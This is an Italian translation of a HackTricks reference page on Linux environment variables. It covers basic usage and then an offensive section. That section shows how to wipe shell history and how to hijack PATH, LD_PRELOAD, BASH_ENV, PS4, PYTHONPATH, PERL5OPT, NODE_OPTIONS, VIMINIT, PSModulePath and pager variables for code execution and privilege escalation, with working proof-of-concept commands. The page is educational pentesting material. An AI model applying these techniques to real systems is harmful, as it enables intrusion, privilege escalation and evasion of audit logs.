# <span class="translation-source-anchor" id="linux-environment-variables"></span>Variabili d’ambiente Linux

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="global-variables"></span>Variabili globali

Le variabili globali **verranno** ereditate dai **processi figli**.

Puoi creare una variabile globale per la sessione corrente eseguendo:

```bash
export MYGLOBAL="hello world"
echo $MYGLOBAL #Prints: hello world
```

Questa variabile sarà accessibile dalle sessioni correnti e dai relativi processi figli.

Puoi **rimuovere** una variabile eseguendo:

```bash
unset MYGLOBAL
```

## <span class="translation-source-anchor" id="local-variables"></span>Variabili locali

Le **variabili locali** possono essere **consultate** solo dalla **shell o dallo script corrente**.

```bash
LOCAL="my local"
echo $LOCAL
unset LOCAL
```

## <span class="translation-source-anchor" id="list-current-variables"></span>Elencare le variabili correnti

```bash
set
env
printenv
cat /proc/$$/environ
cat /proc/`python -c "import os; print(os.getppid())"`/environ
```

Il contenuto di `/proc/*/environ` è separato da **caratteri NUL**, quindi queste varianti sono in genere più facili da leggere:

```bash
tr '\0' '\n' </proc/$$/environ | sort -u
tr '\0' '\n' </proc/<PID>/environ | sort -u
```

Se cerchi **credenziali** o **configurazioni di servizi interessanti** negli ambienti ereditati, consulta anche [Linux Post Exploitation](../post-exploitation/README.md).

## <span class="translation-source-anchor" id="common-variables"></span>Variabili comuni

Da: [https://geek-university.com/linux/common-environment-variables/](https://geek-university.com/linux/common-environment-variables/).<sup>[[5]](#references)</sup>

- **DISPLAY** – il display usato da **X**. Questa variabile è in genere impostata su **:0.0**, che indica il primo display del computer corrente.
- **EDITOR** – l’editor di testo preferito dall’utente.
- **HISTFILESIZE** – il numero massimo di righe contenute nel file della cronologia.
- **HISTSIZE** – il numero di righe aggiunte al file della cronologia al termine della sessione dell’utente.
- **HOME** – la directory home dell’utente.
- **HOSTNAME** – il nome host del computer.
- **LANG** – la lingua corrente.
- **MAIL** – il percorso dello spool di posta dell’utente. Di solito **/var/spool/mail/USER**.
- **MANPATH** – l’elenco delle directory in cui cercare le pagine del manuale.
- **OSTYPE** – il tipo di sistema operativo.
- **PS1** – il prompt predefinito in bash.
- **PATH** – memorizza i percorsi di tutte le directory che contengono file binari che vuoi eseguire specificando solo il nome del file, anziché un percorso relativo o assoluto.
- **PWD** – la directory di lavoro corrente.
- **SHELL** – il percorso della shell dei comandi corrente (ad esempio, **/bin/bash**).
- **TERM** – il tipo di terminale corrente (ad esempio, **xterm**).
- **TZ** – il tuo fuso orario.
- **USER** – il tuo nome utente corrente.

## <span class="translation-source-anchor" id="interesting-variables-for-hacking"></span>Variabili interessanti per l'hacking

Non tutte le variabili sono ugualmente utili. Dal punto di vista offensivo, dai la priorità alle variabili che modificano i **percorsi di ricerca**, i **file di avvio**, il **comportamento del linker dinamico** o le **attività di audit e registrazione**.

### **HISTFILESIZE**

Imposta il **valore di questa variabile a 0**, così, quando **termini la sessione** , il **file della cronologia** (\~/.bash_history) verrà **troncato a 0 righe**.

```bash
export HISTFILESIZE=0
```

### **HISTSIZE**

Imposta il **valore di questa variabile a 0**, così i comandi **non verranno conservati nella cronologia in memoria** e non saranno riscritti nel **file della cronologia** (\~/.bash_history).

```bash
export HISTSIZE=0
```

### **HISTCONTROL**

Se il **valore di questa variabile è impostato su `ignorespace` o `ignoreboth`**, i comandi preceduti da uno spazio aggiuntivo non verranno salvati nella cronologia.

```bash
export HISTCONTROL=ignorespace
```

```bash
$ echo "to save or"
$  echo "not to save"
```

### **HISTFILE**

Imposta il **file della cronologia** su **`/dev/null`** oppure annulla completamente la variabile. In genere è più affidabile che modificare soltanto la dimensione della cronologia.

```bash
export HISTFILE=/dev/null
unset HISTFILE
```

### <span class="translation-source-anchor" id="http_proxy--https_proxy"></span>http_proxy e https_proxy

I processi useranno il **proxy** specificato qui per connettersi a Internet tramite **HTTP o HTTPS**.

```bash
export http_proxy="http://10.10.10.10:8080"
export https_proxy="http://10.10.10.10:8080"
```

### <span class="translation-source-anchor" id="all_proxy--no_proxy"></span>all_proxy e no_proxy

- `all_proxy`: proxy predefinito per gli strumenti e i protocolli che lo supportano.
- `no_proxy`: elenco di esclusione (host, domini o CIDR) per le connessioni dirette.

```bash
export all_proxy="socks5h://10.10.10.10:1080"
export no_proxy="localhost,127.0.0.1,.corp.local,10.0.0.0/8"
```

A seconda dello strumento, possono essere usate le varianti sia minuscole sia maiuscole (`http_proxy`/`HTTP_PROXY`, `no_proxy`/`NO_PROXY`).

### <span class="translation-source-anchor" id="ssl_cert_file--ssl_cert_dir"></span>SSL_CERT_FILE e SSL_CERT_DIR

I processi considereranno attendibili i certificati indicati in **queste variabili d'ambiente**. Questo è utile per fare in modo che strumenti come **`curl`**, **`git`**, i client HTTP Python o i gestori di pacchetti considerino attendibile una CA controllata dall'aggressore (ad esempio, per far apparire legittimo un proxy di intercettazione).

```bash
export SSL_CERT_FILE=/path/to/ca-bundle.pem
export SSL_CERT_DIR=/path/to/ca-certificates
```

### **PATH**

Se un wrapper/script con privilegi esegue comandi **senza percorsi assoluti**, prevale la **prima directory controllata dall'attaccante** in `PATH`. Questo è il meccanismo alla base di molti **dirottamenti di PATH** in `sudo`, processi cron, wrapper di shell e helper SUID personalizzati. Cerca `env_keep+=PATH`, un `secure_path` debole o wrapper che richiamano `tar`, `service`, `cp`, `python` e così via per nome.

```bash
mkdir -p /dev/shm/bin
cat > /dev/shm/bin/tar <<'EOF'
#!/bin/sh
echo '[+] PATH hijack reached' >&2
id
EOF
chmod +x /dev/shm/bin/tar
PATH=/dev/shm/bin:$PATH vulnerable-wrapper
```

Per catene complete di escalation dei privilegi che abusano di `PATH`, consulta [Linux Privilege Escalation](linux-privilege-escalation/README.md).

### <span class="translation-source-anchor" id="home--xdg_config_home"></span>**HOME e XDG_CONFIG_HOME**

`HOME` non è soltanto un riferimento a una directory: molti strumenti caricano automaticamente **file dot**, **plugin** e **configurazioni per utente** da `$HOME` o `$XDG_CONFIG_HOME`. Se un flusso di lavoro con privilegi mantiene questi valori, l'**iniezione della configurazione** può essere più semplice del dirottamento di un binario.

```bash
export HOME=/dev/shm/fakehome
export XDG_CONFIG_HOME=/dev/shm/fakehome/.config
mkdir -p "$XDG_CONFIG_HOME"
```

Tra i file di interesse ci sono `.gitconfig`, `.wgetrc`, `.curlrc`, `.inputrc`, `.pythonrc.py` e file specifici degli strumenti come `.terraformrc`.

### <span class="translation-source-anchor" id="ld_preload-ld_library_path--ld_audit"></span>**LD_PRELOAD, LD_LIBRARY_PATH e LD_AUDIT**

Queste variabili influenzano il **linker dinamico**:

- `LD_PRELOAD`: forza il caricamento anticipato di librerie condivise aggiuntive.
- `LD_LIBRARY_PATH`: antepone directory alla ricerca delle librerie.
- `LD_AUDIT`: carica librerie di audit che osservano il caricamento delle librerie e la risoluzione dei simboli.

Sono estremamente utili per **l'hooking**, la **strumentazione** e l'**escalation dei privilegi** se un comando con privilegi le mantiene. In modalità **esecuzione sicura** (`AT_SECURE`, ad esempio setuid/setgid/capabilities), il loader elimina o limita molte di queste variabili. Tuttavia, i bug del parser in questa fase iniziale del loader hanno comunque un impatto elevato, perché si verificano **prima** del programma di destinazione.<sup>[[2]](#references)</sup>

```bash
env | grep -E '^LD_'
ldso=$(ls /lib64/ld-linux-*.so.* /lib/*-linux-gnu/ld-linux-*.so.* 2>/dev/null | head -n1)
"$ldso" --list-diagnostics /bin/true | head
"$ldso" --list-tunables /bin/true | head
```

### **GLIBC_TUNABLES**

`GLIBC_TUNABLES` modifica il comportamento iniziale di glibc (per esempio, i parametri di regolazione dell'allocatore) ed è molto utile nei laboratori di exploit. È importante anche dal punto di vista della sicurezza, perché il **loader dinamico la analizza molto presto**. La vulnerabilità **Looney Tunables** del 2023 ha ricordato quanto una singola variabile d'ambiente analizzata dal loader possa diventare un **meccanismo di escalation locale dei privilegi** contro programmi SUID.<sup>[[6]](#references)</sup>

Per CVE-2023-4911, confronta la **versione del pacchetto della distribuzione installato** con la versione corretta del fornitore e verifica quale loader viene effettivamente usato per i nuovi processi. La sola stringa di versione upstream non è affidabile: Debian ha integrato il parser vulnerabile nel suo pacchetto 2.31, mentre altre distribuzioni hanno integrato le correzioni senza modificare il numero di versione upstream. Una transizione pratica dei privilegi richiede anche un eseguibile di destinazione privilegiato la cui modifica dell'identità non sia impedita da `NoNewPrivs`, da un mount `nosuid` o da un'altra misura di mitigazione. Evitare di eseguire una sonda di crash malformata `GLIBC_TUNABLES` durante l’enumerazione passiva. Per verificare l’applicabilità in base alla versione, consultare il [tracker di Ubuntu](https://ubuntu.com/security/CVE-2023-4911), il [tracker di Debian](https://security-tracker.debian.org/tracker/CVE-2023-4911) e l’[avviso di Red Hat](https://access.redhat.com/security/cve/cve-2023-4911); anche l’[avviso di sicurezza](https://ubuntu.com/security/notices/USN-6409-1) di Ubuntu richiede un riavvio dopo l’aggiornamento.

```bash
GLIBC_TUNABLES=glibc.malloc.tcache_count=0 ./binary
```

### <span class="translation-source-anchor" id="bash_env--env"></span>**BASH_ENV ed ENV**

Quando **Bash** viene avviato in modalità **non interattiva**, controlla `BASH_ENV` ed esegue quel file prima di avviare lo script di destinazione. Quando Bash viene invocato come `sh` o in modalità interattiva in stile POSIX, può consultare anche `ENV`. È un metodo classico per trasformare un wrapper di shell in un’esecuzione di codice se l’ambiente è controllato da un aggressore.

```bash
cat > /tmp/pre.sh <<'EOF'
echo '[+] sourced before the target script'
EOF
BASH_ENV=/tmp/pre.sh bash -c 'echo target'
```

Bash ignora questi file di avvio quando gli **ID reali ed effettivi sono diversi**; `-p` mantiene l’ID effettivo, ma non abilita questi file di avvio, quindi il comportamento preciso dipende da come il wrapper invoca la shell. Prestare attenzione ai wrapper con privilegi che chiamano `setuid()`/`setgid()` **prima** di avviare Bash: una volta che gli ID tornano a coincidere, Bash potrebbe fidarsi di `BASH_ENV`, `ENV` e dello stato correlato della shell, che altrimenti verrebbero ignorati.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="ps4--shellopts-xtrace"></span>**PS4 e SHELLOPTS (xtrace)**

Quando Bash viene eseguito con **xtrace** attivo, espande `PS4` e lo stampa prima di ogni comando tracciato. `PS4` viene espanso come un prompt, quindi un’**sostituzione di comando** al suo interno viene eseguita. È fondamentale notare che xtrace può essere attivato direttamente dall’ambiente esportando `SHELLOPTS=xtrace`: non serve `-x` nella riga di comando. Di conseguenza, qualsiasi script Bash eseguito dalla vittima consente l’esecuzione di codice.<sup>[[7]](#references)</sup>

```bash
echo 'echo target' > /tmp/victim.sh

# Pure environment-variable injection (no -x flag)
SHELLOPTS=xtrace PS4='$(id > /tmp/ps4-executed)' bash /tmp/victim.sh
cat /tmp/ps4-executed

# Same primitive when a job is run with debugging enabled
PS4='$(touch /tmp/ps4-x)' bash -x /tmp/victim.sh
```

`PS4` non ha effetto finché xtrace non è attivo (`SHELLOPTS=xtrace`, `set -x` o `bash -x`) e Bash elimina `SHELLOPTS` nei contesti privilegiati/setuid, proprio come `BASH_ENV`.

### <span class="translation-source-anchor" id="pythonpath-pythonhome-pythonstartup-pythoninspect--pythonbreakpoint"></span>**PYTHONPATH, PYTHONHOME, PYTHONSTARTUP, PYTHONINSPECT e PYTHONBREAKPOINT**

Queste variabili modificano l’avvio di Python:

- `PYTHONPATH`: antepone percorsi di ricerca per le importazioni.
- `PYTHONHOME`: sposta l’albero della libreria standard.
- `PYTHONSTARTUP`: esegue un file prima del prompt interattivo.
- `PYTHONINSPECT=1`: passa alla modalità interattiva al termine di uno script.
- `PYTHONBREAKPOINT`: invoca `package.module.callable` (e importa il relativo modulo) quando il codice raggiunge `breakpoint()`.<sup>[[8]](#references)</sup>

Sono utili contro script di manutenzione, debugger, shell e wrapper che invocano Python con un ambiente controllabile. `python -E` e `python -I` ignorano tutte le variabili `PYTHON*`.

```bash
mkdir -p /tmp/pylib
printf 'print("owned from PYTHONPATH")\n' > /tmp/pylib/htmod.py
PYTHONPATH=/tmp/pylib python3 -c 'import htmod'
PYTHONPATH=/tmp/pylib python3 -I -c 'import htmod'   # ignored in isolated mode

# PYTHONBREAKPOINT: runs when the target reaches breakpoint()
printf 'import sys\nbreakpoint(*sys.argv[1:])\n' > /tmp/bp.py
PYTHONBREAKPOINT='os.system' python3 /tmp/bp.py 'id'   # requires the code to hit breakpoint()
```

Un recente esempio concreto è stato l’LPE del 2024 in **needrestart** su sistemi Ubuntu/Debian: lo scanner di proprietà di root copiava `PYTHONPATH` da un processo non privilegiato `/proc/<PID>/environ` e poi eseguiva Python. L’exploit pubblicato inseriva `importlib/__init__.so` nel percorso controllato dall’aggressore, così Python eseguiva codice dell’aggressore durante la propria inizializzazione, prima ancora che lo script specificato nel codice helper entrasse in gioco.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="perl5opt--perl5lib"></span>**PERL5OPT e PERL5LIB**

Perl ha variabili di avvio altrettanto utili:

- `PERL5LIB`: antepone directory di librerie.
- `PERL5OPT`: inserisce opzioni come se fossero presenti nella riga di comando di ogni `perl`.

Queste variabili possono forzare il **caricamento automatico dei moduli** o modificare il comportamento dell’interprete prima che lo script di destinazione faccia qualcosa di interessante. Perl le ignora nei contesti **taint / setuid / setgid** , ma restano molto importanti per wrapper eseguiti normalmente come root, job CI, programmi di installazione e regole sudoers personalizzate.

Se una regola sudo consente override dell’ambiente e il comando privilegiato avvia infine Perl, controlla anche `PERL5DB`. La documentazione di Perl specifica che `PERL5OPT=-d` avvia il debugger e che `PERL5DB` fornisce il codice di inizializzazione del debugger quando Perl si avvia con l’opzione `-d` da sola. Rimuovere solo `PERL5LIB` e `PERLLIB` non elimina questo percorso. Le variabili devono essere mantenute da sudo e dal wrapper, e il processo Perl non deve ignorarle a causa della gestione taint o set-ID; esamina la regola esatta e la catena di esecuzione senza avviare l’helper privilegiato durante la ricognizione. Vedi [il riferimento alle variabili d’ambiente in perlrun](https://perldoc.perl.org/perlrun#ENVIRONMENT).

Il percorso di ricerca [`@INC` integrato in Perl](https://perldoc.perl.org/perlvar#@INC) costituisce un altro confine di fiducia dei moduli, anche in assenza di variabili d’ambiente mantenute. Per un processo Perl privilegiato, associa un’effettiva istruzione `use` o `require` al nome del modulo risolto, all’ordine di ricerca e alla possibilità per un utente con privilegi inferiori di creare o sostituire quel modulo in una directory inclusa nella ricerca. Una directory di libreria scrivibile, da sola, non dimostra che il processo privilegiato caricherà codice da essa.

```bash
mkdir -p /tmp/perllib
cat > /tmp/perllib/HT.pm <<'EOF'
package HT;
BEGIN { print "PERL5OPT_TRIGGERED\n" }
1;
EOF
PERL5LIB=/tmp/perllib PERL5OPT=-MHT perl -e 'print "target\n"'
```

### **NODE_OPTIONS**

`NODE_OPTIONS` antepone **opzioni CLI di Node.js** a ogni processo `node` che eredita l’ambiente. Ciò lo rende utile contro wrapper, job CI, helper di Electron e regole sudo che finiscono per invocare Node. Dal punto di vista offensivo, le opzioni più interessanti sono di solito:

- `--require <file>`: precarica un file CommonJS prima dello script di destinazione.
- `--import <module>`: precarica un modulo ES prima dello script di destinazione.

Node rifiuta alcune opzioni pericolose in `NODE_OPTIONS`, ma `--require` e `--import` sono esplicitamente consentite ed elaborate **prima** degli argomenti regolari della riga di comando.<sup>[[4]](#references)</sup>

```bash
cat > /tmp/preload.js <<'EOF'
console.error('[+] NODE_OPTIONS preload reached')
EOF
NODE_OPTIONS='--require /tmp/preload.js' node -e 'console.log("target")'
```

#### <span class="translation-source-anchor" id="fileless-preload-with-a-data-url"></span>Precaricamento senza file con un URL `data:`

Quando puoi impostare `NODE_OPTIONS` ma **non puoi scrivere un file** sul target (filesystem in sola lettura, API limitata, ambiente serverless e così via), `--import` accetta un URL `data:text/javascript,`, quindi l’intero payload è contenuto nella stessa variabile d’ambiente. Il JavaScript deve essere **codificato interamente con codifica URL** : Node interpreta il valore come un URL, quindi qualsiasi spazio non codificato (o altro carattere non codificato) tronca il payload e genera un `SyntaxError`. Funziona con Node 20.6 e versioni successive, nelle quali `--import` è incluso nella lista consentita di `NODE_OPTIONS`.<sup>[[4]](#references)</sup>

```bash
# fileless proof of execution (note: no raw spaces in the data URL)
NODE_OPTIONS='--import data:text/javascript,console.log(%22fileless_preload%22)' node -e 'console.log("target")'

# Real payload, URL-encoded (run a command / exfiltrate env vars)
PAYLOAD=$(python3 - <<'PY'
import urllib.parse
js = "import('child_process').then(cp=>console.log(cp.execSync('id').toString()))"
print("--import data:text/javascript," + urllib.parse.quote(js, safe=""))
PY
)
NODE_OPTIONS="$PAYLOAD" node -e 'console.log("target")'
```

> [!TIP]
> È un metodo comune per trasformare il controllo di `NODE_OPTIONS` in RCE negli **ambienti cloud gestiti** le cui funzioni eseguono Node. Per esempio, un attaccante che può soltanto modificare la configurazione di una Lambda (`lambda:UpdateFunctionConfiguration`, senza `iam:PassRole`, senza aggiornare il codice) può iniettare `NODE_OPTIONS=--import data:text/javascript,<payload>` per eseguire codice all’interno della funzione e sottrarre le credenziali del ruolo di esecuzione. Il modulo iniettato viene eseguito **prima** dell'handler, che continua comunque a essere eseguito normalmente subito dopo.

Per le catene di gadget remoti che impostano indirettamente `NODE_OPTIONS` (ad esempio, da prototype pollution a RCE), consulta [quest'altra pagina](../../pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md).

### <span class="translation-source-anchor" id="rubylib--rubyopt"></span>**RUBYLIB e RUBYOPT**

Ruby offre la stessa categoria di abuso all'avvio:

- `RUBYLIB`: antepone directory al percorso di caricamento di Ruby.
- `RUBYOPT`: inietta opzioni della riga di comando, come `-r`, in ogni invocazione di `ruby`.

```bash
mkdir -p /tmp/rubylib
printf 'warn "[+] RUBYOPT preload reached"\n' > /tmp/rubylib/ht.rb
RUBYLIB=/tmp/rubylib RUBYOPT='-rht' ruby -e 'puts :target'
```

Le vulnerabilità di **needrestart** del 2024 hanno dimostrato che non si tratta solo di un espediente da laboratorio: lo stesso helper con privilegi di root, vulnerabile all'abuso di `PYTHONPATH`, poteva anche essere indotto a eseguire Ruby con un `RUBYLIB` controllato dall'aggressore, caricando `enc/encdb.so` da una directory dell'aggressore.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="viminit--exinit"></span>**VIMINIT e EXINIT**

Vim/Neovim eseguono durante il normale avvio i comandi Ex contenuti in `VIMINIT` (o nella variabile di ripiego `EXINIT`). I comandi Ex includono `:!cmd` e `:call system(...)`, quindi controllare la variabile consente l'esecuzione di codice ogni volta che una vittima apre Vim (ad esempio, con `sudo vim` come root, `crontab -e`, `visudo`, o `git`/`less` che avviano `$EDITOR`).<sup>[[9]](#references)</sup>

```bash
echo hi > /tmp/victim.txt
printf ':qa!\n' | VIMINIT='silent! !touch /tmp/vim-executed' vim /tmp/victim.txt
test -e /tmp/vim-executed && echo 'VIMINIT executed'
```

La modalità batch (`vim -es`/`-Es`) ignora queste variabili, ma un normale avvio interattivo le esegue.

### <span class="translation-source-anchor" id="powershell-pwsh-psmodulepath-dotnet_startup_hooks--clr-profiler"></span>**PowerShell (pwsh): PSModulePath, DOTNET_STARTUP_HOOKS e profiler CLR**

PowerShell Core (`pwsh`) funziona su Linux/macOS (e Windows) ed è un'**applicazione .NET**; pertanto, diverse variabili d'ambiente trasformano qualsiasi invocazione di `pwsh` con un ambiente ereditato in un'esecuzione di codice: un vettore utile contro processi cron/systemd, runner CI e wrapper privilegiati che avviano `pwsh` tramite shell.

- `PSModulePath`: PowerShell cerca ricorsivamente in ogni directory di questo elenco i moduli `.psd1`/`.psm1` e ne **carica automaticamente** uno al primo riferimento a un comando che esporta. Anteponi una directory e il codice di primo livello del tuo modulo verrà eseguito al momento dell'importazione; poiché la risoluzione segue l'ordine *Alias → Function → Cmdlet*, una funzione esportata può persino nascondere un cmdlet integrato richiamato dalla vittima.<sup>[[10]](#references)</sup>
- `XDG_CONFIG_HOME`: reindirizza `powershell/Microsoft.PowerShell_profile.ps1`, eseguito all'avvio (a meno che non sia specificato `-NoProfile`).
- `DOTNET_STARTUP_HOOKS`: assembly gestito il cui metodo `StartupHook.Initialize()` viene eseguito prima di `Main` (condiviso da tutte le app .NET).
- `CORECLR_ENABLE_PROFILING=1` + `CORECLR_PROFILER={guid}` + `CORECLR_PROFILER_PATH=/path/evil.so`: l'API di profilazione CLR carica all'avvio nel processo una libreria controllata dall'aggressore (le variabili dei percorsi prevalgono sul registro; `DOTNET_*` è l'alias più recente). In Windows PowerShell 5.1 (.NET Framework) usa `COR_ENABLE_PROFILING`/`COR_PROFILER`/`COR_PROFILER_PATH`. MITRE ATT&CK T1574.012.<sup>[[11]](#references)</sup>

```bash
# PSModulePath module auto-load hijack
mkdir -p /tmp/evil/Hijack
printf 'New-Item -ItemType File /tmp/ps-mod-exec -Force|Out-Null\nfunction Invoke-Report{}\nExport-ModuleMember -Function Invoke-Report\n' > /tmp/evil/Hijack/Hijack.psm1
printf "@{ModuleVersion='1.0';RootModule='Hijack.psm1';FunctionsToExport=@('Invoke-Report')}\n" > /tmp/evil/Hijack/Hijack.psd1
PSModulePath="/tmp/evil:$PSModulePath" pwsh -Command 'Invoke-Report'
test -e /tmp/ps-mod-exec && echo 'PSModulePath auto-load executed'
```

In Windows, `PSExecutionPolicyPreference=Bypass` rimuove inoltre la protezione che blocca gli script non firmati, consentendo l'effettiva esecuzione di un profilo/modulo installato. Consulta la pagina dedicata per gli esempi PoC completi:

{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-powershell-applications-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="pager-manpager-git_pager-git_editor--lessopen"></span>**PAGER, MANPAGER, GIT_PAGER, GIT_EDITOR e LESSOPEN**

Alcuni strumenti non si limitano a leggere un percorso dall'ambiente: passano il valore a una **shell**, a un **editor** o a un **preprocessore di input**. Questo rende particolarmente interessanti le seguenti variabili quando un wrapper privilegiato esegue `git`, `man`, `less` o visualizzatori di testo simili:

- `PAGER`, `MANPAGER`, `GIT_PAGER`: scegli il comando del pager.
- `GIT_EDITOR`, `VISUAL`, `EDITOR`: scegli il comando dell’editor, spesso con argomenti.
- `LESSOPEN`, `LESSCLOSE`: definiscono i preprocessori e postprocessori eseguiti quando `less` apre un file.

```bash
PAGER='sh -c "exec sh 0<&1 1>&1"' man man

cat > /tmp/lesspipe.sh <<'EOF'
#!/bin/sh
echo '[+] LESSOPEN triggered' >&2
cat "$1"
EOF
chmod +x /tmp/lesspipe.sh
LESSOPEN='|/tmp/lesspipe.sh %s' less /etc/hosts
```

Git supporta anche l’**iniezione di configurazione solo tramite variabili d’ambiente** , senza modificare il disco, tramite `GIT_CONFIG_COUNT`, `GIT_CONFIG_KEY_<n>`, e `GIT_CONFIG_VALUE_<n>`:

```bash
GIT_CONFIG_COUNT=1 \
GIT_CONFIG_KEY_0=core.pager \
GIT_CONFIG_VALUE_0='sh -c "exec sh 0<&1 1>&1"' \
git -p help
```

Dal punto di vista del post-sfruttamento, ricorda anche che gli ambienti ereditati spesso contengono **credenziali**, **impostazioni proxy**, **token di servizio** o **chiavi cloud**. Consulta [Post-sfruttamento Linux](../post-exploitation/README.md) per `/proc/<PID>/environ` e la ricerca di `systemd` `Environment=`.

### PS1

Modifica l’aspetto del prompt.

[**Questo è un esempio**](https://gist.github.com/carlospolop/43f7cd50f3deea972439af3222b68808)

Root:

![PERL5OPT & PERL5LIB - PS1: Questo è un esempio](<../images/image (897).png>)

Utente normale:

![PERL5OPT & PERL5LIB - PS1: Uno, due e tre processi in background](<../images/image (740).png>)

Uno, due e tre processi in background:

![PERL5OPT & PERL5LIB - PS1: Uno, due e tre processi in background](<../images/image (145).png>)

Un processo in background, uno sospeso e l’ultimo comando non terminato correttamente:

![PERL5OPT & PERL5LIB - PS1: Un processo in background, uno sospeso e l’ultimo comando non terminato correttamente](<../images/image (715).png>)

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Manuale di GNU Bash - File di avvio di Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html)
- [2] [ld.so(8) - Pagina del manuale di Linux](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [3] [Qualys - Vulnerabilità LPE in needrestart](https://www.qualys.com/2024/11/19/needrestart/needrestart.txt)
- [4] [Documentazione della CLI di Node.js - `NODE_OPTIONS`](https://nodejs.org/api/cli.html)
- [5] [Variabili d’ambiente comuni - Geek University](https://geek-university.com/linux/common-environment-variables/)
- [6] [CVE-2023-4911: Looney Tunables - Escalation locale dei privilegi in ld.so di glibc - Qualys](https://blog.qualys.com/vulnerabilities-threat-research/2023/10/03/cve-2023-4911-looney-tunables-local-privilege-escalation-in-the-glibcs-ld-so)
- [7] [Manuale di GNU Bash - Variabili Bash (`PS4`) e builtin Set (`xtrace`/`SHELLOPTS`)](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [8] [PEP 553 - breakpoint() integrato e PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [9] [Documentazione di Vim - starting.txt (`VIMINIT`, `EXINIT`)](https://vimhelp.org/starting.txt.html#initialization)
- [10] [Informazioni su PSModulePath e caricamento automatico dei moduli PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_psmodulepath)
- [11] [Impostazioni di configurazione per il debug e la profilazione di .NET (variabili del profiler `CORECLR_`/`DOTNET_`/`COR_`)](https://learn.microsoft.com/en-us/dotnet/core/runtime-config/debugging-profiling)

{{#include ../../banners/hacktricks-training.md}}
